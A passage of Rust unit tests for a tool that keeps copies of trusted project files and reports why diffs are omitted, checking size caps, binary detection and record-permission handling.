        fs::write(tmp.path().join("up.sh"), BEFORE).unwrap();
        let copies = set_of(tmp.path(), &["up.sh"]).copies();
        keep_copies(tmp.path(), "r", &copies).unwrap();
        assert_eq!(kept_copies(tmp.path(), "r"), Some(copies));
        let path = for_dir(tmp.path())
            .unwrap()
            .path(Scope::Project, &copies_record("r"))
            .unwrap();
        fs::set_permissions(&path, fs::Permissions::from_mode(0o644)).unwrap();
        assert_eq!(kept_copies(tmp.path(), "r"), None);
    }

    #[test]
    fn large_binary_and_over_total_files_keep_no_copy_and_the_prompt_says_why() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        let mib = "a".repeat(1023) + "\n";
        let mib = mib.repeat(1024);
        assert_eq!(mib.len() as u64, COPY_FILE_CAP);
        let mut names = Vec::new();
        for i in 0..17 {
            let n = format!("f{i:02}.txt");
            fs::write(root.join(&n), &mib).unwrap();
            names.push(n);
        }
        fs::write(root.join("big.txt"), format!("{mib}x")).unwrap();
        fs::write(root.join("bin.dat"), b"a\0b").unwrap();
        fs::write(root.join("a-latin1.txt"), b"caf\xe9").unwrap();
        names.extend(["big.txt", "bin.dat", "a-latin1.txt"].map(String::from));
        let refs: Vec<&str> = names.iter().map(String::as_str).collect();
        let then = set_of(root, &refs);
        let copies = then.copies();
        let why = |k: &str| match &copies.files[k] {
            KeptText::NotKept { why } => Some(*why),
            KeptText::Text { .. } => None,
        };
        assert_eq!(why("big.txt"), Some(NotKept::Large));
        assert_eq!(why("bin.dat"), Some(NotKept::Binary));
        assert_eq!(why("a-latin1.txt"), Some(NotKept::Binary));
        let kept: Vec<&str> = names[..17]
            .iter()
            .map(String::as_str)
            .filter(|n| why(n).is_none())
            .collect();
        assert_eq!(kept.len(), 16, "the total cap holds 16 files of 1 MiB");
        assert_eq!(why("f16.txt"), Some(NotKept::OverTotal));
        let manifest = then.manifest();
        // Each changed file says why no diff (or no removed lines) is shown.
        fs::write(root.join("big.txt"), "small now\n").unwrap();
        fs::write(root.join("bin.dat"), "text now\n").unwrap();
        fs::write(root.join("f16.txt"), "short\n").unwrap();
        let summary = set_of(root, &refs)
            .summary("x", true, Some(&manifest), Some(&copies))
            .unwrap();
        let note = |path: &str| {
            let c = summary
                .changes
                .iter()
                .find(|c| c.text.starts_with(path))
                .unwrap_or_else(|| panic!("{path}: {summary:?}"));
            c.diff.as_ref().unwrap().notes.join(" ")
        };
        assert!(
            note("big.txt").contains("over 1 MiB when trusted"),
            "{}",
            note("big.txt")
        );
        assert!(
            note("bin.dat").contains("not UTF-8 text when trusted"),
            "{}",
            note("bin.dat")
        );
        assert!(
            note("f16.txt").contains("16 MiB limit"),
            "{}",
            note("f16.txt")
        );
        // A file too large now says so.
        fs::write(root.join("f00.txt"), format!("{mib}x")).unwrap();
        let summary = set_of(root, &refs)
            .summary("x", true, Some(&manifest), Some(&copies))
            .unwrap();
        let f00 = summary
            .changes
            .iter()
            .find(|c| c.text.starts_with("f00.txt"))
            .unwrap();
        let notes = f00.diff.as_ref().unwrap().notes.join(" ");
        assert!(notes.contains("over 1 MiB now"), "{notes}");
    }
}
